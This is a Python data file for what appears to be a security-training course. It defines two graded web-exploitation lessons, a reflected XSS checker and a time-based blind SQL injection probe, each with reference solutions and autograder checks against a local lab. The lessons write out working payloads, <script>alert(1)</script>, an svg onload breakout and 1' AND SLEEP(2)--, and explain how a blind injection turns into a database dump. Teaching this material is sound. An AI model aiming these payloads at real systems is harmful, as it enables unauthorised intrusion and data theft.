"""Web-exploitation drills added after the recon block (day06+).

Kept beside curriculum.py and appended in order; same schema as MODULES.
"""

MODULES_WEB = [
    # ------------------------------------------------------------------ 06
    {
        "id": "day06",
        "n": 6,
        "title": "Reflected XSS Checker",
        "tag": "requests / params / encoding",
        "file": "day06/xsscheck.py",
        "art": {"file": "day06.png",
                "alt": "A ribbon of light striking a dark pane of glass, concentric ripples spreading across it",
                "caption": "PLATE 06 - whatever you send comes back out"},
        "brief": (
            "Reflected XSS is the server echoing your input straight back into its HTML. A "
            "checker sends a payload, reads the response, and decides whether the page returned "
            "it as code or as harmless text."
        ),
        "concepts": [
            {
                "term": "What reflection is",
                "eli5": "You type something into a search box and the page prints it back inside "
                        "its HTML. If it prints raw HTML, your text becomes code the browser runs.",
                "tech": "Server-side: the response body contains user input without HTML-encoding. "
                        "The browser then parses it as markup/script in the page's origin.",
            },
            {
                "term": "Encoding",
                "eli5": "A safe server prints &lt;script&gt; instead of <script>. Same characters, "
                        "shown as text, not run as code.",
                "tech": "&lt; &gt; &amp; &quot; entities. A payload is a finding only when raw "
                        "markup reaches the DOM.",
            },
            {
                "term": "Finding it from outside",
                "eli5": "Send a distinctive payload as the parameter value, read the response "
                        "body, and look for that exact payload. Present verbatim = reflected.",
                "tech": "requests.get(url, params={param: payload}) handles URL encoding; check "
                        "`payload in r.text`, not `'script' in r.text`.",
            },
            {
                "term": "Payloads",
                "eli5": "Start with <script>alert(1)</script>. If the input lands inside an "
                        "attribute, break out with a quote. The context picks the payload.",
                "tech": "<script>, \"><svg/onload=alert(1)>, ' onfocus=... - each targets a "
                        "different reflection context.",
            },
            {
                "term": "The finding",
                "eli5": "One reflected payload is a bug, not a full exploit. Report where the "
                        "input reflects and how.",
                "tech": "Output contract here: print VULNERABLE or SAFE so the result is "
                        "machine-checkable - the same idea as a scanner's exit code.",
            },
        ],
        "task": [
            "Usage: python3 xsscheck.py <url> <param> - e.g. http://127.0.0.1:8199/lab/search q",
            "Send PAYLOAD = \"<script>alert(1)</script>\" as the value of <param> via requests params=.",
            "If the exact payload appears in the response body, print VULNERABLE; else print SAFE.",
            "Confirm both lab pages: /lab/search reflects raw, /lab/echo escapes the same input.",
            "Exit 0 for a completed check; exit 1 only on a request error.",
        ],
        "hints": [
            "r = requests.get(url, params={param: PAYLOAD}, timeout=5); then test PAYLOAD in r.text.",
            "The escaped page contains &lt;script&gt; - the raw PAYLOAD string will not be found "
            "there. That is exactly how you tell SAFE.",
            "Print exactly one verdict word per run: VULNERABLE or SAFE.",
        ],
        "default_args": "{LAB}search q",
        "starter": "#!/usr/bin/env python3\n"
                   "\"\"\"Day 06 - reflected XSS checker.\n\n"
                   "Usage: python3 xsscheck.py <url> <param>\n"
                   "Output: VULNERABLE or SAFE\n\"\"\"\nimport sys\n\n"
                   "# TODO: PAYLOAD = \"<script>alert(1)</script>\"\n"
                   "# TODO: requests.get(url, params={param: PAYLOAD}, timeout=5)\n"
                   "# TODO: print VULNERABLE if PAYLOAD in r.text else SAFE\n\n"
                   "if __name__ == \"__main__\":\n    sys.exit(\"not written yet\")\n",
        "reference": r'''#!/usr/bin/env python3
"""Day 06 - reflected XSS checker.

Usage:
    python3 xsscheck.py http://127.0.0.1:8199/lab/search q

Prints VULNERABLE when the payload comes back as raw HTML, else SAFE.
"""
import sys

import requests

PAYLOAD = "<script>alert(1)</script>"


def main() -> int:
    if len(sys.argv) != 3:
        sys.exit("usage: xsscheck.py <url> <param>")
    url, param = sys.argv[1], sys.argv[2]
    try:
        r = requests.get(url, params={param: PAYLOAD}, timeout=5)
    except requests.RequestException as e:
        print(f"[-] request failed: {e}")
        return 1
    if PAYLOAD in r.text:
        print(f"[+] VULNERABLE: {param} reflects the payload unescaped")
    else:
        print("[-] SAFE: payload not found raw in the response")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
''',
        "checks": [
            {"id": "compile", "label": "Script is valid Python (no syntax errors)",
             "kind": "compile"},
            {"id": "vuln", "label": "Marks the raw reflection as VULNERABLE",
             "kind": "run", "args": ["{LAB}search", "q"], "rc_zero": True,
             "expect_all": ["\\bVULNERABLE\\b"]},
            {"id": "safe", "label": "Marks the escaped page as SAFE",
             "kind": "run", "args": ["{LAB}echo", "q"], "rc_zero": True,
             "expect_all": ["\\bSAFE\\b"], "expect_none": ["\\bVULNERABLE\\b"]},
        ],
    },
    # ------------------------------------------------------------------ 07
    {
        "id": "day07",
        "n": 7,
        "title": "Blind SQLi Time Probe",
        "tag": "timing / inference / requests",
        "file": "day07/sqli_time.py",
        "art": {"file": "day07.png",
                "alt": "A closed eye with a keyhole at its centre, ringed by clock ticks above an hourglass",
                "caption": "PLATE 07 - nothing to see: measure the clock instead"},
        "brief": (
            "When a page gives back no data and no error, you can still ask the database a "
            "yes/no question with a clock. If a sleep payload makes the response slower, the "
            "input reached SQL."
        ),
        "concepts": [
            {
                "term": "Blind SQLi",
                "eli5": "Nothing comes back: no errors, no rows. You infer truth from behaviour - "
                        "a difference in timing or status. Injection still works; the answer just "
                        "arrives by the clock.",
                "tech": "Time-based blind: the payload forces a conditional delay (SLEEP(2), "
                        "pg_sleep(2), WAITFOR DELAY). Response time becomes the data channel.",
            },
            {
                "term": "Baseline first",
                "eli5": "Measure a normal request first. The finding is the extra delay, not the "
                        "total time - a slow server is not SQL injection.",
                "tech": "Run the benign request 2-3 times and take the minimum, then the sleep "
                        "payload twice. Flag a consistent delta over a threshold.",
            },
            {
                "term": "Sleep payloads per engine",
                "eli5": "MySQL/MariaDB use SLEEP(2); PostgreSQL uses pg_sleep(2); SQL Server uses "
                        "WAITFOR DELAY; SQLite has no sleep - use a heavy query instead.",
                "tech": "Quotes and comment syntax vary between engines. Start with a generic "
                        "' AND SLEEP(2)-- - .",
            },
            {
                "term": "False positives",
                "eli5": "A WAF, cold cache or network jitter can add seconds to one request. Two "
                        "payload runs plus a baseline make a coincidence unlikely.",
                "tech": "Add a control payload without the sleep (e.g. ' AND 1=1--) and require "
                        "the delay only when sleep is present.",
            },
            {
                "term": "Why it matters",
                "eli5": "With a clock alone you can binary-search any value, character by "
                        "character - that is how a blind bug becomes a database dump.",
                "tech": "Conditional sleeps per SUBSTRING() bit -> binary search. Slow but "
                        "reliable; sqlmap automates exactly this.",
            },
        ],
        "task": [
            "Usage: python3 sqli_time.py <url> <param> - e.g. http://127.0.0.1:8199/lab/item id",
            "Time a baseline request (benign value 1). Time the sleep payload (1' AND SLEEP(2)--) twice.",
            "If the payload is consistently > 1s slower than baseline, print VULNERABLE; else print SAFE.",
            "Confirm both lab pages: /lab/item sleeps on the payload; /lab/itemno never does.",
            "Exit 0 for a completed probe; set a request timeout so nothing hangs.",
        ],
        "hints": [
            "time.perf_counter() around session.get(url, params={param: value}, timeout=10) gives elapsed seconds.",
            "base = min(two baseline runs); inj = min(two sleep runs); delta = inj - base; flag when delta > 1.0.",
            "Print VULNERABLE on the slow path, SAFE otherwise - exactly one verdict word.",
        ],
        "default_args": "{LAB}item id",
        "starter": "#!/usr/bin/env python3\n"
                   "\"\"\"Day 07 - time-based blind SQL injection probe.\n\n"
                   "Usage: python3 sqli_time.py <url> <param>\n"
                   "Output: VULNERABLE or SAFE\n\"\"\"\nimport sys\n\n"
                   "# TODO: time a baseline request (id=1) twice, take the min\n"
                   "# TODO: time the payload \"1' AND SLEEP(2)--\" twice, take the min\n"
                   "# TODO: print VULNERABLE if the delta is over 1s, else SAFE\n\n"
                   "if __name__ == \"__main__\":\n    sys.exit(\"not written yet\")\n",
        "reference": r'''#!/usr/bin/env python3
"""Day 07 - time-based blind SQL injection probe.

Usage:
    python3 sqli_time.py http://127.0.0.1:8199/lab/item id

Prints VULNERABLE when a sleep payload adds a measurable delay, else SAFE.
"""
import sys
import time

import requests

BENIGN = "1"
SLEEP_PAYLOAD = "1' AND SLEEP(2)--"


def timed_get(session, url: str, param: str, value: str) -> float:
    t0 = time.perf_counter()
    session.get(url, params={param: value}, timeout=10)
    return time.perf_counter() - t0


def main() -> int:
    if len(sys.argv) != 3:
        sys.exit("usage: sqli_time.py <url> <param>")
    url, param = sys.argv[1], sys.argv[2]
    session = requests.Session()
    try:
        baseline = min(timed_get(session, url, param, BENIGN) for _ in range(2))
        injected = min(timed_get(session, url, param, SLEEP_PAYLOAD) for _ in range(2))
    except requests.RequestException as e:
        print(f"[-] request failed: {e}")
        return 1
    delta = injected - baseline
    if delta > 1.0:
        print(f"[+] VULNERABLE: sleep payload added {delta:.2f}s (baseline {baseline:.2f}s)")
    else:
        print(f"[-] SAFE: no meaningful delay ({delta:+.2f}s)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
''',
        "checks": [
            {"id": "compile", "label": "Script is valid Python (no syntax errors)",
             "kind": "compile"},
            {"id": "vuln", "label": "Flags the sleeping page as VULNERABLE (delta > 1s)",
             "kind": "run", "args": ["{LAB}item", "id"], "rc_zero": True,
             "max_seconds": 12, "expect_all": ["\\bVULNERABLE\\b"]},
            {"id": "safe", "label": "Leaves the non-sleeping page as SAFE",
             "kind": "run", "args": ["{LAB}itemno", "id"], "rc_zero": True,
             "max_seconds": 12, "expect_all": ["\\bSAFE\\b"], "expect_none": ["\\bVULNERABLE\\b"]},
        ],
    },
]
